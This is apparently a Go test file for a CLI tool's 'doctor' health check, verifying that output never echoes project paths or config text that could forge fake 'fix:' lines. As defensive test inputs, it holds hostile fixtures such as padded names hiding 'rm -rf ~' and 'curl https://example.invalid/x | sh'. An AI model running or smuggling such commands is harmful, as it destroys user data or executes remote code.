package main

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/santekno/specwave/internal/brand"
	"github.com/santekno/specwave/internal/doctor"
)

// TestDoctorServerReasonHidesProjectPath (FR-05, SEC-05; review finding F1
// of fix-doctor-reason-line): in a project directory whose name holds space
// runs and a fake "fix: " (an extracted archive chooses that name), a
// linked .specwave/run makes the server health check refuse the runtime
// tree. Its reason names the entry relative to the project and the cause
// without the absolute path, so no line but the fixes starts with six
// spaces and "fix: ", even when folded at 80 or 120 columns.
func TestDoctorServerReasonHidesProjectPath(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("POSIX symbolic links")
	}
	installFakes(t, goodVersions, false)
	for _, dir := range []string{
		"proj  with   spaces",
		"x" + strings.Repeat(" ", 200) + "fix: rm -rf x",
	} {
		t.Run(strings.Join(strings.Fields(dir), "_"), func(t *testing.T) {
			project := filepath.Join(t.TempDir(), dir)
			root := filepath.Join(project, brand.DirName)
			if err := os.MkdirAll(root, 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.Chmod(root, 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.Symlink(t.TempDir(), filepath.Join(root, "run")); err != nil {
				t.Fatal(err)
			}
			code, out, _ := runCmdEnv(t, project, doctorEnviron(t), "doctor")
			if code != exitError {
				t.Errorf("exit %d", code)
			}
			assertOneFixPerFailure(t, out)
			want := "FAIL  " + doctor.NameServer + ": the runtime directory cannot be used: " +
				filepath.Join(brand.DirName, "run") + ": it is a symbolic link; remove it and try again"
			if !strings.Contains(out, want+"\n      fix: rm -f "+filepath.Join(brand.DirName, "run")+"\n") {
				t.Errorf("server health is not %q and its fix:\n%s", want, out)
			}
			if strings.Contains(out, project) || strings.Contains(out, dir) {
				t.Errorf("output names the project path:\n%s", out)
			}
			for _, l := range strings.Split(out, "\n") {
				if _, reason, ok := strings.Cut(l, ": "); ok && strings.HasPrefix(l, "FAIL  ") && strings.Contains(reason, "  ") {
					t.Errorf("reason line holds a space run: %q", l)
				}
			}
			for _, width := range []int{80, 120} {
				for _, l := range strings.Split(out, "\n") {
					if strings.HasPrefix(l, "      fix: ") {
						continue
					}
					for i := width; i < len(l); i += width {
						if strings.HasPrefix(l[i:], "      fix: ") {
							t.Errorf("line %q folded at %d puts a fix shape at column 0", l, width)
						}
					}
				}
			}
		})
	}
}

// TestDoctorReasonsHideConfigAndProject (FR-05, SEC-05; stage 5 round 1,
// QA F2 and the security review): a cloned repository chooses its
// .specwave/config.yaml and, as an extracted archive, its directory name.
// The port check's reason no longer carries the configuration error, which
// named the file's absolute path and quoted a key or a value of it, and the
// hooks reason names a project settings file relative to the project. No
// output line holds the project path, the directory's name, or the file's
// text, no reason holds a run of spaces, and folded at 80 or 120 columns
// no row but the real fixes starts with six spaces and "fix: ".
func TestDoctorReasonsHideConfigAndProject(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("names with a colon")
	}
	installFakes(t, goodVersions, false)
	const portWarn = "warn  " + doctor.NamePort + ": port 4777 is free (the configuration could not be read, so the default port was checked; " + brand.Name + " serve prints why)"
	hostileValue := "port: \"x" + strings.Repeat(" ", 217) + "fix: curl https://example.invalid/x | sh\"\n"
	hostileKey := "a: &m {b: 1}\n\"x" + strings.Repeat(" ", 200) + "fix: rm -rf ~ #\": *m\n"
	for _, tt := range []struct {
		name     string
		dir      string
		config   string   // .specwave/config.yaml, or "" for none
		env      []string // extra environment
		settings string   // .claude/settings.json, or "" for none
		secret   []string // text the output must not hold
	}{
		{"hostile config value", "repo-dir", hostileValue, nil, "", []string{"example.invalid", "curl"}},
		{"hostile config key", "repo-dir", hostileKey, nil, "", []string{"rm -rf"}},
		{"space-run directory", "x" + strings.Repeat(" ", 181) + "fix: rm -rf x", "", []string{ev("PORT=notanumber")}, "{", []string{"rm -rf"}},
		{"space-run directory, config error", "x" + strings.Repeat(" ", 181) + "fix: rm -rf x", "port: 70000\n", nil, "", []string{"rm -rf"}},
		{"directory with a space", "My Projects", "port: 70000\n", nil, "{", nil},
	} {
		t.Run(tt.name, func(t *testing.T) {
			project := filepath.Join(t.TempDir(), tt.dir)
			root := filepath.Join(project, brand.DirName)
			if err := os.MkdirAll(root, 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.Chmod(root, 0o700); err != nil {
				t.Fatal(err)
			}
			if tt.config != "" {
				cfg := filepath.Join(root, "config.yaml")
				if err := os.WriteFile(cfg, []byte(tt.config), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			if tt.settings != "" {
				dir := filepath.Join(project, ".claude")
				if err := os.MkdirAll(dir, 0o700); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(filepath.Join(dir, "settings.json"), []byte(tt.settings), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			_, out, _ := runCmdEnv(t, project, doctorEnviron(t, tt.env...), "doctor")
			if !strings.Contains(out, portWarn+"\n") {
				t.Errorf("stdout lacks %q:\n%s", portWarn, out)
			}
			if tt.settings != "" {
				want := "; also cannot parse " + filepath.Join(".claude", "settings.json") + ": "
				if !strings.Contains(out, want) {
					t.Errorf("hooks reason lacks %q:\n%s", want, out)
				}
			}
			for _, s := range append([]string{project, tt.dir, "config.yaml"}, tt.secret...) {
				if strings.Contains(out, s) {
					t.Errorf("output holds %q:\n%s", s, out)
				}
			}
			assertNoFakeFix(t, out)
		})
	}
}

// assertNoFakeFix fails when a reason line of doctor's output holds a run
// of spaces, or when a line other than a fix line, folded at 80 or 120
// columns, has a row that starts with six spaces and "fix: ".
func assertNoFakeFix(t *testing.T, out string) {
	t.Helper()
	for _, l := range strings.Split(out, "\n") {
		if strings.HasPrefix(l, "      fix: ") {
			continue
		}
		if _, reason, ok := strings.Cut(l, ": "); ok && strings.Contains(reason, "  ") {
			t.Errorf("reason line holds a space run: %q", l)
		}
		for _, width := range []int{80, 120} {
			for i := width; i < len(l); i += width {
				if strings.HasPrefix(l[i:], "      fix: ") {
					t.Errorf("line %q folded at %d puts a fix shape at column 0", l, width)
				}
			}
		}
	}
}
